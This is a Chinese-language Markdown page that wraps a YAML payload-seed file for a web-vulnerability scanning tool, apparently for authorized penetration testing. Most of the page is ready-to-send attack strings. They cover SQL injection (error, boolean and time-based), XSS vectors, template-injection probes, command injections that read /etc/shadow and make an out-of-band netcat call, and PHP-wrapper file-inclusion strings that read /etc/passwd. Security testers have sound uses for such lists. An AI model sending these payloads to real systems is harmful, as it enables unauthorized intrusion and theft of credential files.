# SQL 注入高级载荷（通用）

在通用错误/布尔/时间盲注种子之上叠加的 SQL 注入变体。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# aimy-skill advanced payload seeds (layered on top of built-in seeds)
# Loaded by tools.payload_engine._load_yaml_overrides at first use.
seeds:
  sqli:
    error:
      - raw: "' AND CAST((SELECT VERSION()) AS SIGNED INT)-- "
        ctx: ["string"]
      - raw: "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sys.tables))-- "
        ctx: ["string"]
      - raw: "'; SELECT CASE WHEN 1=1 THEN 1 ELSE 1/0 END-- "
        ctx: ["string"]
      - raw: "' AND 1=(SELECT 1/0)-- "
        ctx: ["string"]
    boolean_true:
      - raw: "' AND 1=1 AND RAND()<1-- "
        ctx: ["string"]
      - raw: "1 AND 1=1 AND 1 IN (SELECT 1)-- "
        ctx: ["numeric"]
    boolean_false:
      - raw: "' AND 1=2 AND RAND()<1-- "
        ctx: ["string"]
      - raw: "1 AND 1=2 AND 1 IN (SELECT 1)-- "
        ctx: ["numeric"]
    time_mysql:
      - raw: "' AND SLEEP(3) AND 'a'='a"
        dbms: "MySQL"
    time_postgres:
      - raw: "'; SELECT CASE WHEN 1=1 THEN pg_sleep(3) END-- "
        dbms: "PostgreSQL"
  xss:
    html:
      - raw: "<svg><script>alert(document.domain)</script></svg>"
        ctx: ["all"]
      - raw: "<img src=x onerror=alert(1) onmouseover=alert(2)>"
        ctx: ["all"]
      - raw: "<math><mtext><img src=x onerror=alert(1)>"
        ctx: ["all"]
    attr:
      - raw: "\\\" autofocus onfocus=alert(1)//"
        ctx: ["all"]
  ssti:
    detect:
      - raw: "{{7*7}}"
        indicator: "49"
        ctx: ["all"]
      - raw: "<%= 7*7 %>"
        indicator: "49"
        ctx: ["all"]
  cmdi:
    output:
      - raw: "; cat /etc/shadow"
        indicator: "root:"
        ctx: ["all"]
      - raw: "; ls -la /etc/"
        indicator: "passwd"
        ctx: ["all"]
    blind_oob:
      - raw: "; nc -zv {{oob_domain}} 80"
        type: "dns"
        ctx: ["all"]
  lfi:
    php_wrappers:
      - raw: "php://filter/read=string.rot13/resource=/etc/passwd"
        type: "rot13"
        ctx: ["all"]
      - raw: "php://filter/convert.iconv.utf-8.utf-16/resource=/etc/passwd"
        type: "iconv"
        ctx: ["all"]
```

整理自 aimy-skill 的 `payload_seeds/advanced.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
